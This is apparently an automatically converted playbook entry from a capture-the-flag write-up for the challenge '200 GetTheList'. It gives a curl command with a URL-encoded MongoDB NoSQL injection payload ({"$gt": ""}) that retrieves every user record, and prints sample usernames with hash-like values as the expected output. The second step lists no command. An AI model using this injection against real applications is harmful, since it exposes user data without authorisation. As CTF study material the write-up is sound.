---
id: challenge-200-getthelist-440671
name: 200 GetTheList
description: Solution ======== To solve the problem you need to find out that it is vulnerable to NoSQL injection, since the application is using a MongoDB. To solve the problem you need to retrieve all data from the users in the database. The list: Flag 1195254
category: misc
triggers: [200 getthelist, general, ctf challenges, getthelist]
tools: [curl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf-challenges-53885cc72647
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 200 GetTheList

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf-challenges-53885cc72647.json` (`TECH-30344F0EE40CAC7B`)
**Source validation:** `imported`

## When to use

- 200 GetTheList
- general
- CTF Challenges

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl 'http:///user/%7B%22$gt%22:%20%22%22%7D' -H 'Host: '
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** sgaivota_7148e4934addcddf2cbfe5460f80dee8b87762bfbb45f38c79a2385f398b6052,8e6b3890f99e5153fc786f4a32d3b3c00bc5d5c1432ff9ffcb22d3ecc5e1f687 bruce_0f0c13b699793c02382b2767f9de3234a0fd4a9cd6853757d6a2a86a2b46e4a3,56c7fd904eb97e9834ca476a5636335ab1a9ae6b48ffc433e3a1682679c37d58 chuck_3079ed4ab72f4c4eb3702eab8ac463af21e54ce49cce5bbf9909f3a71a58e6c0,75d8c434c2537748f01aa4e86e7c379ac71e261bbb890666750fdb7a8184f4c0

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
